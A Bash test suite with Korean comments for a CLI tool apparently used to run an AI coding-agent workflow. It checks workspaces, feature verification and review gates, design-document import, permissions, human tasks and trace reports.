  mkdir -p web/src/shared
  git mv server/src/main/kotlin/app/domain/Order.kt web/src/shared/Order.kt
  : > "$WS_LOG"
  assert_exit 0 h feature verify move
  assert_eq "$(ws_builds)" "server:server web:web" "(지운 쪽과 만든 쪽, 설정 순서)"
}

test_review_checklist_unions_workspace_criteria() {
  make_workspace_project
  ws_patch '.workspaces += [{name: "app", dir: "app", preset: "android"}]'   # 이 기능과 무관한 워크스페이스
  git add -A && git commit -qm app
  h feature add --id api --desc API --acceptance true --workspaces server,web >/dev/null 2>&1
  printf 'package app.domain\n\nclass Total\n' > server/src/main/kotlin/app/domain/Total.kt
  h feature verify api >/dev/null 2>&1
  local prompt partial
  prompt="$(h prompt review api)"
  assert_contains "$prompt" "- B1:"
  assert_contains "$prompt" "- F1:"
  assert_contains "$prompt" "## 스택 footgun — server (spring) (각각 점검)"
  assert_contains "$prompt" "## 스택 footgun — web (nextjs) (각각 점검)"
  assert_not_contains "$prompt" "- A1:" "(선언도 변경도 없는 워크스페이스의 기준은 넣지 않는다)"
  partial="$(full_checklist api | jq -c '.checks |= map(select(.id | test("^(REQ|REG|Q[0-9])$")))')"
  h feature review api --verdict-json "$partial" >/dev/null 2>&1
  assert_eq "$(status_of api)" "pending"
  assert_contains "$(field_of api lastFailure)" "B1"
  assert_contains "$(field_of api lastFailure)" "F1"
  h feature verify api >/dev/null 2>&1
  assert_exit 0 h feature review api --verdict-json "$(full_checklist api)"
  assert_eq "$(status_of api)" "reviewed"
}

test_implement_prompt_names_workspace_and_its_format_command() {
  make_workspace_project
  ws_patch '.workspaces[1].overrides.build += {formatCommand: "npx prettier --write .", formatCheckCommand: "npx prettier --check ."}'
  h feature add --id ui --desc 화면 --acceptance true --workspaces web >/dev/null 2>&1
  local out
  out="$(h prompt implement ui)"
  assert_contains "$out" "워크스페이스: web (web/ · nextjs) — 빌드는 그 폴더에서 \`echo web:"
  assert_contains "$out" "\`cd web && npx prettier --write .\` 로 포맷을 맞춘다"
  assert_not_contains "$out" "워크스페이스: server"
  assert_contains "$out" "## F1."
  assert_not_contains "$out" "## B1."
  assert_contains "$(h prompt implement ui --mode shared)" "게이트(\`cd web && npx prettier --check .\`)"
}

# 기능 분해 표에 화면 · 워크스페이스 열을 더한다 (write_design 의 표는 세 열이다)
with_workspace_column() {  # with_workspace_column <doc> <calc-sub 칸> <calc-mul 칸>
  awk -v a="$2" -v b="$3" '
    /^\| id \| 설명 \| acceptance \|$/ { print "| id | 설명 | acceptance | 화면 | 워크스페이스 |"; header = 1; next }
    header && /^\|---/ { print "|---|---|---|---|---|"; header = 0; next }
    /^\| calc-sub \|/ { sub(/ \|$/, " | - | " a " |") }
    /^\| calc-mul \|/ { sub(/ \|$/, " | - | " b " |") }
    { print }' "$1" > "$1.tmp" && mv "$1.tmp" "$1"
}

test_design_workspace_column_scopes_baseline_and_import() {
  make_workspace_project
  ws_patch '.workspaces[0].overrides.design = {baselineChecks: [{id: "S1", title: "동시 수정 경합", ask: "동시에 고칠 수 있는가"}]}
            | .workspaces[1].overrides.design = {baselineChecks: [{id: "W1", title: "로딩 · 에러 · 빈 상태", ask: "세 상태가 있는가"}]}'
  local doc
  doc="$(h design new screens)"
  assert_contains "$(cat "$doc")" "| id | 설명 | acceptance | 화면 | 앞 기능 | 보안 | 워크스페이스 |" "(선택 열은 이름으로 찾는다 — 워크스페이스 열이 끝에 붙는다)"
  assert_contains "$(cat "$doc")" "| S1 | 동시 수정 경합 |"
  assert_contains "$(cat "$doc")" "| W1 | 로딩 · 에러 · 빈 상태 |"
  doc="$(h design new api-only --workspaces server)"
  assert_contains "$(cat "$doc")" "| S1 |"
  assert_not_contains "$(cat "$doc")" "| W1 |"

  write_design docs/design/calc.md "결정됨"
  with_workspace_column docs/design/calc.md server bogus
  assert_contains "$(h design check docs/design/calc.md --json | jq -r '.problems[]')" "기능 calc-mul 의 워크스페이스 'bogus' 가 설정에 없다"
  write_design docs/design/calc.md "결정됨"
  with_workspace_column docs/design/calc.md server -
  assert_contains "$(h design check docs/design/calc.md --json | jq -r '.problems[]')" "## 기본 동작 점검" "(server 의 점검 항목을 요구한다)"
  append_baseline_section docs/design/calc.md '| S1 | 동시 수정 경합 | 해당 없음 |  | 값을 저장하지 않는다 |'
  assert_exit 0 h design check docs/design/calc.md
  assert_eq "$(h design features docs/design/calc.md --json | jq -c 'map(.workspaces)')" '[["server"],null]'
  h design import docs/design/calc.md >/dev/null
  assert_eq "$(jq -c '[.features[] | .workspaces]' .harness/features.json)" '[["server"],null]'
}

test_feature_workspaces_are_validated_and_edit_reopens() {
  make_workspace_project
  assert_exit 2 h feature add --id a --desc 에이 --acceptance true --workspaces nope
  h feature add --id a --desc 에이 --acceptance true --workspaces web,-,web >/dev/null 2>&1
  h feature add --id b --desc 비 --acceptance true --workspaces - >/dev/null 2>&1
  assert_eq "$(jq -c '[.features[] | .workspaces]' .harness/features.json)" '[["web"],null]' "(- 는 적지 않는다, 비면 필드도 없다)"
  assert_contains "$(h feature list)" "[web]"
  git add -A && git commit -qm ledger
  h feature verify a >/dev/null 2>&1
  assert_eq "$(status_of a)" "verified"
  h feature edit a --workspaces web,server >/dev/null
  assert_eq "$(status_of a)" "pending" "(게이트가 도는 폴더가 바뀌면 판정은 무효)"
  assert_eq "$(jq -c '.features[0].workspaces' .harness/features.json)" '["web","server"]'
  h feature edit a --workspaces '' >/dev/null
  assert_eq "$(jq -c '.features[0] | has("workspaces")' .harness/features.json)" "false"
  assert_exit 2 h feature edit a --workspaces nope
  ws_patch 'del(.workspaces)'
  assert_exit 2 h feature add --id c --desc 씨 --acceptance true --workspaces web
}

test_permissions_cover_every_workspace_build_command() {
  make_workspace_project
  local added
  added="$(h permissions --json | jq -r '.added[]')"
  assert_contains "$added" 'Bash(./gradlew test --console=plain)'
  assert_contains "$added" 'Bash(echo server:${PWD##*/} >> '
  assert_contains "$added" 'Bash(echo web:${PWD##*/} >> '
}

test_mcp_recommendation_is_tagged_with_its_workspace() {
  make_workspace_project
  local bin out
  bin="$(fake_claude_bin 'playwright: npx -y @playwright/mcp@latest - ✔ Connected')"
  out="$(PATH="$bin:$PATH" h mcp --json)"
  assert_eq "$(jq -c '[.[] | {name, workspaces, state}]' <<<"$out")" '[{"name":"playwright","workspaces":["web"],"state":"connected"}]'
  assert_contains "$(jq -r '.[0].reviewHint' <<<"$out")" "먼저 백그라운드로 띄운다: cd web && npm run dev"
}

test_preflight_notes_missing_dir_and_stops_on_unknown_ledger_workspace() {
  make_workspace_project
  ws_patch '.workspaces += [{name: "android", dir: "android", preset: "android"}]'
  git add -A && git commit -qm android
  local out
  out="$(PATH="$(path_without_extras)" h feature preflight --json)"
  assert_eq "$(jq -r .ok <<<"$out")" "true"
  assert_contains "$(jq -r '.notes[]' <<<"$out")" "android (android/ · android) 의 폴더가 아직 없다"
  assert_eq "$(jq -c '[.workspaces[].name]' <<<"$out")" '["server","web","android"]'
  assert_not_contains "$(jq -r '.notes[]' <<<"$out")" "테스트 약화를 감시하지 않는"
  ws_patch '.workspaces += [{name: "guide", dir: "docs", overrides: {testGuard: {testCasePattern: "", assertionPattern: "", skipPattern: ""}}}]'
  git add -A && git commit -qm guide
  out="$(PATH="$(path_without_extras)" h feature preflight --json)"
  assert_contains "$(jq -r '.notes[]' <<<"$out")" "테스트 약화를 감시하지 않는 워크스페이스: guide"
  ws_patch 'del(.workspaces[] | select(.name == "guide"))'
  git add -A && git commit -qm "guide 뺌"
  h feature add --id ui --desc 화면 --acceptance true --workspaces web >/dev/null 2>&1
  ws_patch 'del(.workspaces[] | select(.name == "web"))'
  git add -A && git commit -qm "web 을 뺐다"
  out="$(PATH="$(path_without_extras)" h feature preflight --json)"
  assert_eq "$(jq -r .ok <<<"$out")" "false"
  assert_contains "$(jq -r '.problems[]' <<<"$out")" "설정에 없는 워크스페이스를 가리킨다: ui(web)"
}

test_runtime_lens_runs_per_workspace_in_its_dir() {
  make_workspace_project
  ws_patch '.workspaces[1].overrides.runtime = {enabled: true, appId: "web-app",
      setup: [{name: "실행", command: "basename \"$PWD\" > {dir}/where"}],
      screens: [{name: "첫 화면", command: "printf PNG > {out}"}], log: "echo 웹 로그", teardown: []}'
  h feature add --id ui --desc 화면 --acceptance true --workspaces web >/dev/null 2>&1
  assert_exit 0 h feature verify ui
  local dir
  dir="$(jq -r '.features[0].lastRuns[0].dir' .harness/features.json)"
  assert_eq "$(jq -r '.features[0].lastRuns[0].workspace' .harness/features.json)" "web"
  assert_eq "$(jq -r '.features[0] | has("lastRun")' .harness/features.json)" "false" "(루트 실행 결과 칸은 그대로)"
  assert_contains "$dir" "-web"
  assert_eq "$(cat "$dir/where")" "web" "(그 폴더에서 돈다)"
  local out
  out="$(h review --context ui)"
  assert_contains "$out" "## 실행 확인 — web"
  assert_contains "$out" "웹 로그"
  ws_patch '.workspaces[1].overrides.runtime.setup = [{name: "실행", command: "exit 1"}]'
  h feature verify ui >/dev/null 2>&1
  assert_eq "$(field_of ui lastFailure)" "실행 확인(web) 실패"
}

# 워크스페이스가 없는 프로젝트는 워크스페이스를 넣기 전(14b3c2e)과 출력이 글자 하나 다르지 않다 (tests/golden/no-workspaces.sh)
test_no_workspaces_outputs_are_unchanged() {
  local out difference
  out="$(mktemp -d)"
  bash "$ROOT/tests/golden/no-workspaces.sh" "$HARNESS" "$out" >/dev/null 2>&1
  # 추적 중(HARNESS_TRACE)에는 차이를 자르지 않는다 — Windows CI 에서 bash -x 줄이 40줄에서 잘려 원인을 못 봤다(T32)
  difference="$(diff -r "$ROOT/tests/golden/no-workspaces" "$out" | head -"$([[ -n "${HARNESS_TRACE:-}" ]] && echo 3000 || echo 40)")"
  assert_eq "$difference" "" "(골든과 다르다)"
  rm -rf "$out"
}

# ── 현장 보고 O · P ────────────────────────────────────────────────
# jq 경로를 점 없이 써도 된다 — build 를 jq 가 함수 호출로 읽고 오류를 냈다(현장 보고 P7)
test_config_accepts_path_without_leading_dot() {
  assert_eq "$(h config -r build.testCommandWhen)" "audit"
  assert_eq "$(h config build | jq -r .testCommandWhen)" "audit"
  assert_eq "$(h config '.loop | .maxAttempts')" "3" "(jq 식은 그대로)"
}

# 건너뛴 단계가 있으면 마지막 줄이 "통과" 가 아니다 — 사람도 루프도 마지막 줄만 본다(현장 보고 P1)
test_ci_does_not_call_skipped_stages_a_pass() {
  local out
  out="$(h ci 2>&1)"
  assert_contains "$out" "⚠️ harness ci: 건너뛴 단계 3개(compile · format · test) — 통과가 아니다"
  assert_not_contains "$out" "✅ harness ci 통과"
  assert_exit 0 h ci
  assert_exit 1 env HARNESS_STRICT=1 bash "$HARNESS" ci
  jq '.build += {compileCommand: "true", formatCheckCommand: "true", testCommand: "true"}' .harness/project.json > p && mv p .harness/project.json
  assert_contains "$(h ci 2>&1)" "✅ harness ci 통과"
  assert_exit 0 env HARNESS_STRICT=1 bash "$HARNESS" ci
}

# 빌드 파일(build.requiresFiles)이 생기기 전에는 빌드 명령을 건너뛰고, 생긴 뒤부터 돈다. 한 번 생긴 파일을 지우면 건너뛰지 않는다(현장 보고 O4)
test_build_commands_wait_for_required_build_file() {
  jq '.build += {requiresFiles: ["pyproject.toml"], compileCommand: "echo compiled >> .git/build.log", formatCheckCommand: "true", testCommand: "true"}' \
    .harness/project.json > p && mv p .harness/project.json
  git commit -qam "빌드 명령"
  local out
  out="$(h ci 2>&1)"
  assert_contains "$out" "⏭️  build: 빌드 파일이 아직 없다(pyproject.toml) — compile · format · test 를 건너뛴다"
  assert_contains "$out" "건너뛴 단계 3개"
  assert_contains "$(h feature preflight 2>&1)" "빌드 파일이 아직 없다(pyproject.toml)"
  add_feature calc "계산" 'true'
  h feature verify calc >/dev/null 2>&1
  assert_eq "$(status_of calc)" "verified"
  assert_eq "$(test -f .git/build.log && echo ran || echo skipped)" "skipped" "(빌드 파일이 생기기 전에는 게이트도 건너뛴다)"
  echo '[project]' > pyproject.toml && git add pyproject.toml && git commit -qm "골격"
  assert_contains "$(h ci 2>&1)" "✅ harness ci 통과"
  assert_eq "$(cat .git/build.log)" "compiled"
  git rm -q pyproject.toml
  jq '.build.compileCommand = "test -f pyproject.toml"' .harness/project.json > p && mv p .harness/project.json
  assert_exit 1 h ci "(지운 빌드 파일로 게이트를 피하지 못한다)"
}

# 소스가 있는데 테스트 명령이 비었으면 사전 점검이 알린다. 막지는 않는다(현장 보고 P5)
test_preflight_notes_missing_test_command_and_detected_formatter() {
  add_feature calc "계산" 'true'
  local out
  out="$(h feature preflight --json)"
  assert_eq "$(jq -r .ok <<<"$out")" "true"
  assert_contains "$(jq -r '.notes | join(" ")' <<<"$out")" "소스 파일 2개가 있는데 build.testCommand 가 비어 있다"
  echo '{"devDependencies": {"prettier": "^3"}}' > package.json && git add package.json && git commit -qm "포매터"
  assert_contains "$(h feature preflight --json | jq -r '.notes | join(" ")')" \
    "포맷 검사 명령이 비어 있는데 Prettier 가 설정돼 있다 — .harness/project.json 의 build 에 넣고 harness permissions 를 다시 돌린다"
}

# 루프 밖에서 한 일을 trace 에 남긴다 — 설계 전 단계(조사 · 수집)가 기록에서 통째로 빠졌다(현장 보고 P4)
test_trace_note_records_work_outside_the_loop() {
  assert_exit 2 h trace note ""
  assert_exit 2 h trace note "메모" --feature nope
  h trace note "원문 10개를 받아 캐시에만 두었다" >/dev/null 2>&1
  add_feature calc "계산" 'true'
  h trace note "실패 처리 시험 8가지를 손으로 돌렸다" --feature calc >/dev/null 2>&1
  assert_eq "$(jq -sc '[.[] | select(.event == "note") | {note, feature}]' .harness/trace.jsonl)" \
    '[{"note":"원문 10개를 받아 캐시에만 두었다","feature":null},{"note":"실패 처리 시험 8가지를 손으로 돌렸다","feature":"calc"}]'
  h trace report >/dev/null 2>&1
  assert_contains "$(cat .harness/runs/report.md)" "## 메모 — 루프 밖에서 남긴 것"
  assert_contains "$(cat .harness/runs/report.md)" " calc: 실패 처리 시험 8가지를 손으로 돌렸다"
}

# 요구 하나를 기능 여럿이 나눠 맡는다 — 도구에 맞추려고 1차 문서의 요구를 쪼갰다(현장 보고 O1)
test_design_trace_lets_features_share_a_requirement() {
  write_design docs/design/calc.md "결정됨" "" "1차" "| SR-305 | SRS §3.5 | sub, mul | calc-sub, calc-mul | 함수 존재 |"
  assert_exit 0 h design check docs/design/calc.md
  assert_eq "$(h design trace docs/design/calc.md --json | jq -c '{total, mapped, perFeature}')" \
    '{"total":4,"mapped":3,"perFeature":{"calc-mul":2,"calc-sub":2}}' "(기능마다 하나로 센다)"
  write_design docs/design/calc.md "결정됨" "" "1차" "| SR-305 | SRS §3.5 | sub | calc-sub, calc-div | 함수 존재 |"
  assert_contains "$(h design check docs/design/calc.md)" "요구 SR-305 의 기능 'calc-div' 가 기능 분해에 없다"
  write_design docs/design/calc.md "결정됨" "" "1차" "| SR-305 | SRS §3.5 | sub | calc-sub, 범위 밖 | 함수 존재 |"
  assert_contains "$(h design check docs/design/calc.md)" '"범위 밖" 은 기능 id 와 함께 적지 않는다'
}

with_depends_column() {  # with_depends_column <doc> <calc-sub 앞 기능> <calc-mul 앞 기능>
  awk -v a="$2" -v b="$3" '
    /^\| id \| 설명 \| acceptance \|$/ { print "| id | 설명 | acceptance | 화면 | 앞 기능 |"; header = 1; next }
    header && /^\|---/ { print "|---|---|---|---|---|"; header = 0; next }
    /^\| calc-sub \|/ { sub(/ \|$/, " | - | " a " |") }
    /^\| calc-mul \|/ { sub(/ \|$/, " | - | " b " |") }
    { print }' "$1" > "$1.tmp" && mv "$1.tmp" "$1"
}

# 기능 분해의 "앞 기능" 열이 dependsOn 으로 간다 — 병렬 루프가 앞 기능보다 먼저 시작하지 않게(현장 보고 O2 · J3)
test_design_import_carries_depends_on_column() {
  write_design docs/design/calc.md "결정됨"
  with_depends_column docs/design/calc.md calc-mul -
  assert_contains "$(h design check docs/design/calc.md)" "기능 calc-sub 의 앞 기능 'calc-mul' 가 표에서 아래에 있다"
  write_design docs/design/calc.md "결정됨"
  with_depends_column docs/design/calc.md - calc-mul
  assert_contains "$(h design check docs/design/calc.md)" "기능 calc-mul 이 자기 자신을 앞 기능으로 적었다"
  write_design docs/design/calc.md "결정됨"
  with_depends_column docs/design/calc.md calc-div -
  assert_contains "$(h design check docs/design/calc.md)" "기능 calc-sub 의 앞 기능 'calc-div' 가 기능 분해에도 원장에도 없다"
  h feature add --id base --desc 기반 --acceptance true >/dev/null 2>&1
  write_design docs/design/calc.md "결정됨"
  with_depends_column docs/design/calc.md base calc-sub
  assert_exit 0 h design check docs/design/calc.md
  assert_eq "$(h design features docs/design/calc.md --json | jq -c 'map(.dependsOn)')" '[["base"],["calc-sub"]]'
  h design import docs/design/calc.md >/dev/null
  assert_eq "$(jq -c '[.features[] | .dependsOn]' .harness/features.json)" '[null,["base"],["calc-sub"]]'
}

# 설계 결정의 "이유" 가 사람 결정과 함께 구현 지시문에 들어간다(현장 보고 O7)
test_design_import_carries_decision_reasons() {
  write_design docs/design/calc.md "사람 결정: 로컬 저장소"
  awk '/^\| ID \| 결정 \| 선택 \| 근거 기준 \| 상태 \|$/ { print "| ID | 결정 | 선택 | 근거 기준 | 상태 | 이유 |"; header = 1; next }
       header && /^\|---/ { print "|---|---|---|---|---|---|"; header = 0; next }
       /^\| D2 \|/ { sub(/ \|$/, " | 오프라인에서도 써야 한다 — 서버 저장은 버렸다 |") }
       { print }' docs/design/calc.md > d.tmp && mv d.tmp docs/design/calc.md
  assert_exit 0 h design check docs/design/calc.md
  h design import docs/design/calc.md >/dev/null
  assert_eq "$(jq -c '.features[0].decisions' .harness/features.json)" \
    '[{"question":"D2 저장 방식","answer":"로컬 저장소","reason":"오프라인에서도 써야 한다 — 서버 저장은 버렸다"}]'
  assert_contains "$(h feature brief calc-sub)" "- D2 저장 방식 → 로컬 저장소 (이유: 오프라인에서도 써야 한다 — 서버 저장은 버렸다)"
}

# 후속 과제의 area 가 아직 통과하지 않은 기능 id 면 그 기능의 구현 지시문에 붙는다(현장 보고 O9)
test_review_follow_ups_reach_the_named_feature() {
  add_feature sub "빼기" 'true'
  add_feature mul "곱하기" 'true'
  add_feature done-one "끝난 것" 'true'
  echo 'export const d = 1;' > src/d.js
  h feature verify done-one >/dev/null 2>&1; h feature review done-one --approve >/dev/null 2>&1; h feature record done-one >/dev/null 2>&1
  assert_eq "$(status_of done-one)" "passing"
  h feature verify sub >/dev/null 2>&1
  h feature review sub --verdict-json "$(full_checklist sub | jq -c '. + {followUps: [
      {area: "설계 · mul", note: "어댑터 약속은 application 레이어에 둔다"},
      {area: "done-one", note: "통과한 기능에는 붙지 않는다"},
      {area: "운영", note: "로그 보관 기간을 정한다"}]}')" >/dev/null
  assert_eq "$(jq -c '.features[] | select(.id == "mul") | .followUps' .harness/features.json)" '[{"from":"sub","note":"어댑터 약속은 application 레이어에 둔다"}]'
  assert_eq "$(jq -c '.features[] | select(.id == "done-one") | .followUps' .harness/features.json)" "null"
  assert_contains "$(h feature brief mul)" "[다른 기능의 검증자가 이 기능에 넘긴 후속 과제 — 이 기능의 범위에서 다룬다]"
  assert_contains "$(h feature brief mul)" "- 어댑터 약속은 application 레이어에 둔다 (sub 검증에서)"
  h trace report >/dev/null 2>&1
  assert_contains "$(cat .harness/runs/report.md)" "어댑터 약속은 application 레이어에 둔다 → mul 의 구현 지시문에 붙였다"
  assert_not_contains "$(cat .harness/runs/report.md)" "통과한 기능에는 붙지 않는다 →"
}

# 사람 작업: 끝날 때까지 막는 기능을 고르지 않고, 보고서 · 요약의 "사람이 할 일" 에 나온다(현장 보고 O8)
test_human_tasks_hold_features_until_done() {
  add_feature collector "수집기" 'true'
  add_feature other "다른 것" 'true'
  assert_exit 2 h human add collector --task "겹치는 id"
  assert_exit 2 h human add fixtures --task "고정본" --blocks nope
  h human add fixtures --task "수집기 시험용 HTML 고정본" --blocks collector >/dev/null
  assert_eq "$(jq -c '.features[0].waitsFor' .harness/features.json)" '["fixtures"]'
  assert_eq "$(h feature next --json | jq -r .id)" "other" "(사람 작업을 기다리는 기능은 고르지 않는다)"
  assert_contains "$(h human list)" "- fixtures [open] 수집기 시험용 HTML 고정본 — 막는 기능: collector"
  assert_contains "$(CLAUDE_PROJECT_DIR="$PWD" h hook session < /dev/null 2>/dev/null)" "사람 작업: fixtures — 수집기 시험용 HTML 고정본"
  h trace report >/dev/null 2>&1
  assert_contains "$(cat .harness/runs/report.md)" '- 사람 작업: fixtures — 수집기 시험용 HTML 고정본 (막는 기능: collector) → 끝나면 `harness human done fixtures`'
  assert_contains "$(cat .harness/runs/report.md)" "- 대기: collector ← fixtures(사람 작업)"
  assert_contains "$(h human done fixtures --note "tests/fixtures/ 에 넣었다")" "풀린 기능: collector"
  assert_eq "$(jq -c '.features[0] | has("waitsFor")' .harness/features.json)" "false"
  assert_eq "$(h feature next --json | jq -r .id)" "collector"
  assert_exit 2 h human done fixtures
  assert_contains "$(h human list --all)" "fixtures [done]"
}

append_human_section() {  # append_human_section <doc> <행...>
  local doc="$1"; shift
  printf '\n## 사람 작업\n\n| id | 내용 | 막는 기능 |\n|---|---|---|\n' >> "$doc"
  printf '%s\n' "$@" >> "$doc"
}

test_design_import_carries_human_tasks() {
  write_design docs/design/calc.md "결정됨"
  append_human_section docs/design/calc.md "| calc-sub | 겹치는 id | - |" "| labels | 정답 라벨 | calc-div |"
  local out
  out="$(h design check docs/design/calc.md)"
  assert_contains "$out" "사람 작업 id 'calc-sub' 가 기능 id 와 같다"
  assert_contains "$out" "사람 작업 labels 이 막는 기능 'calc-div' 가 기능 분해에도 원장에도 없다"
  write_design docs/design/calc.md "결정됨"
  append_human_section docs/design/calc.md "| labels | 정답 라벨 50개 | calc-mul |" "| measure | 격리 실측 1회 | - |"
  assert_exit 0 h design check docs/design/calc.md
  assert_contains "$(h design import docs/design/calc.md)" "· 사람 작업 2개"
  assert_eq "$(jq -c '[.humanTasks[] | {id, blocks, status}]' .harness/features.json)" \
    '[{"id":"labels","blocks":["calc-mul"],"status":"open"},{"id":"measure","blocks":[],"status":"open"}]'
  assert_eq "$(jq -c '[.features[] | .waitsFor]' .harness/features.json)" '[null,["labels"]]'
  assert_not_contains "$(h design import docs/design/calc.md)" "사람 작업" "(이미 있는 사람 작업은 건너뛴다)"
}

# Python 프리셋: pyproject.toml 로 고르고, 기준의 Python 줄만 남긴다. generic 에 language 를 두면 프리셋을 가리킨다(현장 보고 O3)
test_python_preset_is_detected_and_keeps_python_lines() {
  local dir
  dir="$(mktemp -d)"
  ( cd "$dir" && git init -q && echo '[project]' > pyproject.toml && bash "$HARNESS" init --no-git-hooks >/dev/null 2>&1 )
  assert_eq "$(jq -r .preset "$dir/.harness/project.json")" "python"
  local criteria
  criteria="$(cd "$dir" && bash "$HARNESS" design criteria)"
  assert_contains "$criteria" "(Python) 불변 값은 \`@dataclass(frozen=True)\`"
  assert_not_contains "$criteria" "(Java) 불변 값은"
  assert_contains "$criteria" "S1 동시 수정 경합"
  assert_eq "$(cd "$dir" && bash "$HARNESS" config -r .build.testCommand)" "uv run pytest -q"
  rm -rf "$dir"
  jq '.language = "python"' .harness/project.json > p && mv p .harness/project.json
  local out
  out="$(h config 2>&1)"
  assert_contains "$out" 'python 는 프리셋이다 — "preset": "python" 로 쓴다'
}

test_spring_criteria_drop_python_lines_even_without_language() {
  jq '.preset = "spring"' .harness/project.json > p && mv p .harness/project.json
  local criteria
  criteria="$(h design criteria)"
  assert_contains "$criteria" "(Java) 불변 값은"
  assert_contains "$criteria" "(Kotlin) 불변 값은"
  assert_not_contains "$criteria" "(Python)"
}

# ── 현장 보고 Q ────────────────────────────────────────────────────
# 범위에 트리에도 기준선에도 없는 경로(만들었다 지운 조사용 파일)가 섞여도 기록이 기준선에 들어간다. 섞이면 git 이 아무것도 담지 않아
#   기준선이 그대로였고, 뒤에 범위 없는 기능을 보관할 때 통과한 파일이 쓸려 나갔다(현장 보고 Q P1-1)
test_record_puts_scope_into_baseline_even_with_vanished_paths() {
  use_ledger_mode
  add_feature x "엑스" 'test -f src/x.js'
  add_feature y "와이" 'test -f src/y.js'
  h feature preflight >/dev/null 2>&1
  echo 'export const x = 1;' > src/x.js
  echo 'debug' > probe.log
  printf 'probe.log\n' > .gitignore
  h feature claim x --files src/x.js,src/probe.tmp,probe.log,.gitignore >/dev/null
  verify_and_review x
  assert_exit 0 h feature record x
  assert_eq "$(status_of x)" "passing"
  assert_eq "$(git show "$(jq -r .tree .harness/baseline.json):src/x.js")" "export const x = 1;" "(범위의 파일이 기준선에 들어갔다)"
  h feature start y >/dev/null
  echo 'export const y = 1;' > src/y.js
  h feature ask y --question "y 의 형식은?" >/dev/null 2>&1   # 범위 없는 기능을 보관한다
  assert_eq "$(status_of y)" "needs-decision"
  assert_eq "$(cat src/x.js 2>/dev/null)" "export const x = 1;" "(통과한 파일은 보관되지 않는다)"
  assert_eq "$(test -e src/y.js && echo left || echo parked)" "parked"
}

# 기준선이 이미 통과한 기능의 파일을 놓쳤으면(옛 버전이 남긴 것) 그 내용이 검증한 해시와 같을 때 기준선에 담는다
test_preflight_heals_baseline_missing_verified_files() {
  use_ledger_mode
  add_feature x "엑스" 'test -f src/x.js'
  h feature preflight >/dev/null 2>&1
  local before
  before="$(jq -r .tree .harness/baseline.json)"
  echo 'export const x = 1;' > src/x.js
  verify_and_review x
  h feature record x >/dev/null 2>&1
  jq --arg t "$before" '.tree = $t' .harness/baseline.json > b.tmp && mv b.tmp .harness/baseline.json   # 기록을 놓친 기준선
  local out
  out="$(h feature preflight --json)"
  assert_contains "$(jq -r '.notes | join(" ")' <<<"$out")" "이미 받아들인 내용을 기준선에 맞췄다(하네스 밖 커밋 · 통과한 기능이 검증한 내용): src/x.js"
  assert_eq "$(git show "$(jq -r .tree .harness/baseline.json):src/x.js")" "export const x = 1;"
  echo '// 손으로 고침' >> src/x.js
  jq --arg t "$before" '.tree = $t' .harness/baseline.json > b.tmp && mv b.tmp .harness/baseline.json
  assert_not_contains "$(h feature preflight --json | jq -r '.notes | join(" ")')" "기준선에 맞췄다" "(검증한 내용과 다르면 담지 않는다 — drift 가 맡는다)"
}

# 승인 대기 기능의 설명을 바꾸면 옛 정의로 만든 보관본을 승인하지 않게 다시 연다(현장 보고 Q P2-3)
test_edit_reopens_awaiting_approval_feature() {
  use_ledger_mode
  add_feature pay "결제 15분" 'test -f src/payment.js'
  h feature preflight >/dev/null 2>&1
  echo 'export const pay = () => true;' > src/payment.js
  verify_and_review pay
  h feature record pay >/dev/null 2>&1
  assert_eq "$(status_of pay)" "awaiting-approval"
  assert_contains "$(h feature edit pay --desc "결제 2시간")" "→ pending"
  assert_contains "$(field_of pay lastFailure)" "승인 대기의 보관본(옛 정의)으로 승인하지 않고 다시 구현"
  assert_eq "$(jq -r '.features[0].parked.ref' .harness/features.json)" ".harness/parked/pay.patch" "(보관본은 참고로 남는다)"
  assert_contains "$(h feature brief pay)" "[앞 시도의 변경은 보관돼 있다 — .harness/parked/pay.patch]"
}

# "사람 결정: 미정" 은 답이 아니다(현장 보고 Q P3-1)
test_design_check_treats_undecided_answer_as_unresolved() {
  write_design docs/design/calc.md "사람 결정: 미정 — 서버 저장도 검토"
  assert_exit 1 h design check docs/design/calc.md
  assert_eq "$(h design check docs/design/calc.md --json | jq -c '.unresolved')" '[{"id":"D2","decision":"저장 방식","options":"없음 · 로컬 저장소"}]'
  write_design docs/design/calc.md "사람 결정: TBD"
  assert_exit 1 h design check docs/design/calc.md
  write_design docs/design/calc.md "사람 결정: 미정형 그대로 둔다"
  assert_exit 1 h design check docs/design/calc.md "(미정으로 시작하면 막는다 — 답이면 다른 말로 적는다)"
  write_design docs/design/calc.md "사람 결정: 로컬 저장소"
  assert_exit 0 h design check docs/design/calc.md
}

# 재검증마다 같은 후속 과제가 다시 와도 보고서에는 한 번만(현장 보고 Q P3-3)
test_report_keeps_one_copy_of_repeated_follow_up() {
  add_feature sub "빼기" 'true'
  h feature verify sub >/dev/null 2>&1
  local verdict
  verdict="$(full_checklist sub | jq -c '. + {followUps: [{area: "설계", note: "같은 메모"}]}')"
  h feature review sub --verdict-json "$verdict" >/dev/null
  h feature reset sub >/dev/null 2>&1; h feature verify sub >/dev/null 2>&1
  h feature review sub --verdict-json "$verdict" >/dev/null
  h trace report >/dev/null 2>&1
  assert_eq "$(grep -c "같은 메모" .harness/runs/report.md)" "1"
}

# 역할별 모델: 실행기는 기본 haiku, 구현자 · 검증자는 세션 모델. 모양이 틀리면 사전 점검이 막는다(현장 보고 Q P2-6)
test_preflight_carries_loop_models() {
  assert_eq "$(h feature preflight --json | jq -c .models)" '{"runner":"haiku"}'
  jq '.loop.models = {runner: "", implementer: "opus", reviewer: "Bad Model"}' .harness/project.json > p && mv p .harness/project.json
  local out
  out="$(h feature preflight --json)"
  assert_contains "$(jq -r '.problems | join(" ")' <<<"$out")" "loop.models.reviewer 는 모델 별칭(haiku · sonnet · opus)이나 모델 id 다"
  assert_eq "$(jq -c .models <<<"$out")" '{"implementer":"opus","reviewer":"Bad Model"}'
}

# 커밋 운용에서 반려된 시도가 트리에 남은 채 루프가 끝나면(사용량 등) 보관한다 — 다음 실행의 사전 점검이 막히지 않고,
#   다음 구현이 되살려 반려 사유만 고친다(현장 보고 O11)
test_loop_end_parks_rejected_attempt_for_resume_in_commit_mode() {
  add_feature x "엑스" 'test -f src/x.js'
  h feature start x >/dev/null
  echo 'export const x = 1;' > src/x.js
  h feature verify x >/dev/null 2>&1
  h feature review x --reject --reason "음수에서 틀린다" >/dev/null 2>&1
  assert_eq "$(status_of x)" "pending"
  h trace report --stop-reason usage-limit >/dev/null 2>&1
  assert_eq "$(git status --porcelain -- src)" "" "(트리가 깨끗하다)"
